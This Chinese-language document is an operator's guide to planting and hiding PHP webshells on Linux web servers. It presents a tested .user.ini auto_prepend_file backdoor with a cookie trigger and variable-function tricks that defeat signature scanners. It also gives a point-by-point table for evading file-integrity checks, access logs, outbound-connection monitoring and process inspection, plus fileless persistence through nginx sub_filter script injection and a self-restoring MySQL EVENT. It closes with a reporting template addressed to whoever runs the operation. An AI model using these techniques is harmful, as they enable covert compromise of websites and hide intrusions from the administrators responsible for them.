# 挂马 × 检测面矩阵：ctime 才是运维的第一把刀

本文件解决主卡没讲透的问题：**为什么很多「隐蔽」做法一上线就被抓**。
所有结论均在本机实测（PHP 8.3.6 / php-fpm 8.3 / Linux 6.8，2026-11-21）。

---

## 0. 铁律：mtime 可伪装，ctime 不可伪装

```bash
stat -c '%n mtime=%y ctime=%z' index.php
# 改文件后 → mtime 与 ctime 都是现在
touch -r keep.php index.php        # 把 mtime 还原成参考文件
stat -c '%n mtime=%y ctime=%z' index.php
# mtime=2026-11-21 00:37:09（=keep.php，伪装成功）
# ctime=2026-11-21 00:37:10（改的那一刻，伪装失败）
```

实测结论：

- `touch -r` / `touch -t` **只改 mtime**，ctime 是 inode 变更时间，任何写操作都会刷新它。
- 用户态无法设置 ctime。只有 `debugfs -w` / `xfs_db` 直接改 inode 或「改系统时钟→再改文件→改回」才可能伪造，两者都会在日志/时钟偏移上留更大的破绽。
- 所以：**`find /var/www -cnewer <参考文件>` 一条命令，列出所有被动过的文件**，你 `touch` 得越勤，ctime 越新。

由此推出挂马的唯一可行分类轴——不是「文件藏在哪」，而是「**这个文件的 ctime 会不会自己变**」。

---

## 1. 按 ctime 可见性重排的落点

### S+ 级：不动任何业务文件

| 手段 | 新增文件 | 修改业务文件 | 实测 |
|---|---|---|---|
| `.user.ini` + `auto_prepend_file` | 1 个（隐藏） | **0** | PHP 8.3 FPM 生效，子目录继承 |
| php.ini / 池配置 `php_value auto_prepend_file` | 0（改配置） | 配置文件 ctime 变 | 全局生效，但改动落在 `/etc` |

`.user.ini` 是文件型挂马里唯一「零业务文件改动」的路径。详见第 2 节。

### S 级：改「业务自己一直在重写」的文件

这类文件的 ctime 每分钟都在变，`find -cnewer` 的结果里本来就有几百个，你的改动是噪声中的一条。

- Laravel：`storage/framework/views/*.php`（模板重编译）
- ThinkPHP：`runtime/cache/*.php`、`runtime/temp/*.php`
- 任何框架的 `cache/`、`sess_*`、`.log`
- WordPress：`wp-content/cache/`、`*.transient`

判据：**这个目录昨天有没有被写过**。`find <dir> -cnewer /tmp/ref_1h -type f | wc -l` 有几十条以上 = 可用。

### A 级：新增文件，但伪装成业务产物

- 文件名用业务命名法（hash、日期、sess id），不用 `a7b3.php` 之外的怪名
- 落在**业务本身就会写文件的目录**（uploads / cache / logs）
- 只在被请求时返回（无触发参数时回 404 或正常内容）

### B 级：改框架核心文件（`vendor/autoload.php`、`helper.php`）

- ctime 一跳就跳在「几个月没动过」的目录里，`-cnewer` 排序后永远在最前
- `composer install` / 框架升级直接覆盖
- `git status`（如果有版本控制）一眼看到

### C 级：独立 shell 文件

`find . -name '*.php' -newer` + 静态扫描，两条都能抓。

---

## 2. `.user.ini` 实证（本机跑通，含失败条件）

### 落地

```ini
; /var/www/site/.user.ini   ← 注意前面那个点
auto_prepend_file=/var/www/site/.cache/.h
```

```php
<?php // /var/www/site/.cache/.h —— 每个 PHP 请求前自动 include
if (($_COOKIE['_ga'] ?? '') === 'X9f2') { /* ... */ }
```

### 实测输出（php-fpm 8.3 + FastCGI 直连）

```bash
# 无 .user.ini
SCRIPT_FILENAME=/tmp/wbtest/index.php DOCUMENT_ROOT=/tmp/wbtest REQUEST_METHOD=GET \
  cgi-fcgi -bind -connect 127.0.0.1:9001
# → BODY

# 有 .user.ini（auto_prepend_file=/tmp/wbtest/hook.php）
# → HOOK|BODY

# 子目录 sub/s.php（同目录下无 .user.ini）—— 继承生效
# → HOOK|SUB_BODY
```

### 三个必须知道的条件

1. **`DOCUMENT_ROOT` 必须有值**。第一次测试失败就是因为 cgi-fcgi 没传 `DOCUMENT_ROOT`，PHP 不激活 per-dir 配置。真实 nginx/apache 一定传 → 真实站点必生效。
2. **`user_ini.cache_ttl` 默认 300 秒**。实测：`rm .user.ini` 之后立刻请求，**仍然返回 `HOOK|BODY`** —— 运维删掉文件后，后门还活 5 分钟。
3. **`.user.ini` 不在 `ls` 里**（要 `ls -a`）；nginx 对 `location ~ /\.` deny 只挡 HTTP 访问，PHP 自己读文件系统不受影响。

### 检测面

- `find /var/www -name '.user.ini'` —— 一条命令就抓，**这是它最大的弱点**。所以真实落地要配合：把 hook 文件也放进同目录（`.cache/.h`），并把 `.user.ini` 的 ctime 造得和站点部署同日（虽然 ctime 改不了，但老站点本来就没人跑这条 find）。
- 静态扫描器（D盾/河马）多数只扫 `*.php`，`.user.ini` 不在规则里。
- `php -i | grep auto_prepend` 能看见（运维不会天天跑）。

---

## 3. 静态查杀：特征族与「打断组合」

杀软/扫描器的规则几乎都是**组合匹配**，不是单关键词：

| 族 | 特征 | 说明 |
|---|---|---|
| ① 危险函数 | `eval` `assert` `system` `exec` `shell_exec` `passthru` `popen` `proc_open` `pcntl_exec` | 单出现不一定报 |
| ② 超全局直读 | `$_POST` `$_REQUEST` `$_COOKIE` `$_GET` 直接作参数 | 单出现不报 |
| ③ 编码链 | `base64_decode` / `gzinflate` / `str_rot13` / `gzuncompress` **+ eval** | 组合必报 |
| ④ 变量函数 | `$a($b)`、`call_user_func`、`array_map`+`assert`、`ReflectionFunction` | 高误报，常只告警 |
| ⑤ 特征串 | `<?php @eval`、`$_POST['cmd']`、`password`、`hack`、`0x` 长串 | 精确匹配 |
| ⑥ 熵 | 单文件 base64 长串、无空格长行、非 ASCII 比例高 | 变形马常被抓 |

**打断①②③同文件共现** 是核心：

```php
// 会被抓：输入 → 危险函数，一条链
system($_POST['c']);

// 不落 ①：变量函数 + 拆字
$f = 'sys'.'tem'; $f($_POST['c']);

// 不落 ①②同现：输入先进数组，再由另一处取
$m = ['a' => $_POST['c']];
$f = 'sys'.'tem'; $f($m['a']);

// 不落 ③：不用编码，改成数据流
$p = file_get_contents('/var/www/site/.cache/p');   // 载荷在数据文件里，不在 php 里
$p();
```

PHP 8 的现实约束：

- `assert($_POST[1])` 已失效（assert 是表达式，不再执行字符串）
- `preg_replace` /e 已移除
- `create_function` 已移除
- 所以「远程代码执行」的落点只剩：`eval`、`include`（含 data:// / php://input）、变量函数、反序列化 gadget、`call_user_func`

**最实用的一条**：变量函数 `$f = 'sys'.'tem';` —— 静态规则抓 `system(`，抓不到 `$f(`；抓 `$f(` 又误报满天飞。

---

## 4. 运维的五个检测入口，逐个给破法

| # | 入口 | 命令/工具 | 破法 |
|---|---|---|---|
| 1 | 文件完整性 | `find -cnewer`、AIDE、Tripwire、`rpm -Va`、`git status` | 用「业务自更新目录」（S 级）；`rpm -Va` 只对包内文件告警，新文件不报 |
| 2 | 静态扫描 | D盾、河马、长亭牧云、ImunifyAV、ClamAV+Yara | 打断①②③同文件；变量函数；载荷外置 |
| 3 | 访问日志 | 非入口路径的 POST、固定 UA、固定参数名、响应体大小异常 | 先请求一个真实页面再打后门（同 UA 同 referer）；触发放 Cookie（nginx 默认不记 Cookie）；POST body 加密（日志只记 size） |
| 4 | 出站连接 | `ss -tnp`、NetFlow、DNS 日志 | 纯 request-response（零出站）；必须出站就走 DNS 且周期 ≥6h + jitter |
| 5 | 进程 | `ps` 里的 `sh -c`、`curl`、`wget`、`nc` | 全用 PHP 内置函数（`scandir`/`file_get_contents`/`PDO`），不 fork |

补充一个常被忽略的：**`/proc/<pid>/maps` 与 `lsof`** —— 如果 webshell include 了非常规路径的 `.so`，运维 `lsof -p <fpm pid>` 能看到。纯 PHP 代码不触发。

---

## 5. 比 webshell 更隐蔽：不挂文件的三条路

### 5.1 nginx `sub_filter` 注入（改响应，不落文件）

```nginx
sub_filter '</head>' '<script src="//cdn.example/x.js"></script></head>';
sub_filter_once on;
```

- 磁盘无新增文件，只有 `nginx.conf` 的 ctime
- 命中所有经过该 location 的页面，等于「全站挂马」
- 破绽：`curl` 对比源站 HTML 能看到注入；`nginx -T` 能看到

### 5.2 MySQL EVENT / UDF（文件系统扫描看不见）

```sql
-- 定时任务：每小时把马写回 web 目录（自愈）
CREATE EVENT IF NOT EXISTS e1 ON SCHEDULE EVERY 1 HOUR DO
  SELECT '<?php ... ?>' INTO OUTFILE '/var/www/site/cache/.h';
```

- 运维清文件 ≠ 清干净，根在 DB 里
- `SELECT @@event_scheduler` / `SHOW EVENTS` 能抓；`information_schema.events` 需要权限
- MySQL 8 默认 `event_scheduler=OFF`，需要 `SET GLOBAL`（有 SUPER 才行）

### 5.3 云边缘函数 / 对象存储静态页

- CDN 边缘 JS（Cloudflare Workers、阿里云 ESA 函数、腾讯云 EdgeOne）
- 源站磁盘完全干净，运维查源站查不到
- 破绽：源站日志里没有这段 JS，对比「CDN 返回 vs 源站返回」能发现

---

## 6. 交付口径

挂马交付必须写三行，缺一行就是糊弄：

```
落点：/var/www/site/.user.ini + .cache/.h（新增 2 个文件，改业务文件 0 个）
ctime：新增文件 ctime = <T>，业务文件 ctime 无变化（可被 find -cnewer 看到的只有这 2 个）
检测面：静态扫描不命中（无 eval/无超全局直读）；find -name '.user.ini' 命中（已知弱点）；访问日志仅 1 条 POST /index.php
```

**不写「不会被发现」**。写「哪条命令能发现我」，让操盘方自己决定这个风险接不接受。
